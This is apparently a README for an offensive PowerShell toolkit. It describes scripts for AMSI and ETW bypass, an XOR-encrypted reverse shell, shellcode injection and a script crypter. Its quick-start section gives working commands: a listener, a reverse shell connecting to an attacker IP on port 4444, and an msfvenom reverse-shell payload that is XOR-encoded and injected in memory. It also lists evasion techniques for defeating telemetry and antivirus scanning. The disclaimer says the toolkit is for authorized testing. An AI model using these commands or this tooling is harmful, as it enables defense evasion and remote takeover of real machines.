# PowerShell Obfuscation Toolkit

Offensive PowerShell scripts with AMSI/ETW bypass and string obfuscation for authorized security testing.

## Scripts

| Script | Purpose |
|--------|---------|
| `Invoke-Stealth.ps1` | AMSI + ETW bypass — patches `AmsiScanBuffer` and `EtwEventWrite` in memory. All strings XOR-decoded at runtime. |
| `Invoke-Connect.ps1` | Encrypted reverse shell with XOR command channel, auto-reconnect, and integrated bypass. |
| `Invoke-Load.ps1` | x64 shellcode injector — `VirtualAlloc` + `CreateThread` + `WaitForSingleObject` with XOR-decoded shellcode. |
| `New-Crypt.ps1` | Script crypter — wraps any `.ps1` in AES-256+XOR encryption with self-decrypting AMSI bypass wrapper. |
| `Start-Listener.py` | Python listener for `Invoke-Connect` — handles XOR+Base64 encrypted I/O. |

## Quick Start

### Reverse Shell

**Attacker (Kali):**
```bash
python3 Start-Listener.py -p 4444 -k 0xAA
```

**Target (Windows PowerShell):**
```powershell
. .\Invoke-Stealth.ps1
. .\Invoke-Connect.ps1
Invoke-Connect -IP 192.168.1.100 -Port 4444 -Key 0xAA
```

### Shellcode Injection

```powershell
# Generate XOR-encoded shellcode (on Kali):
# msfvenom -p windows/x64/shell_reverse_tcp LHOST=192.168.1.100 LPORT=4444 -f raw | \
#   python3 -c "import sys,base64; raw=sys.stdin.buffer.read(); print(base64.b64encode(bytes(b^0xAA for b in raw)).decode())"

. .\Invoke-Load.ps1
Invoke-Load -Bytes "<base64-xor-shellcode>" -XorKey 0xAA
```

### Encrypt Any Script

```powershell
. .\New-Crypt.ps1
New-Crypt -InputFile .\payload.ps1 -OutputFile .\payload_enc.ps1
# Output has: random var names + AMSI bypass + AES+XOR decryption stub
```

## Evasion Techniques

- **AMSI bypass**: Patches `AmsiScanBuffer` to return `E_INVALIDARG` + sets `amsiInitFailed` as fallback
- **ETW bypass**: Patches `EtwEventWrite` to return `STATUS_SUCCESS` (drops telemetry)
- **String obfuscation**: All sensitive strings (type names, API names) are XOR-encoded byte arrays decoded at runtime
- **Random names**: Add-Type namespaces, class names, and wrapper variables are randomized per execution
- **Encrypted channel**: Reverse shell I/O is XOR + Base64 encoded
- **Layered encryption**: Crypter uses AES-256-CBC + XOR with random keys

## Disclaimer

For authorized security testing, red team engagements, and educational purposes only.
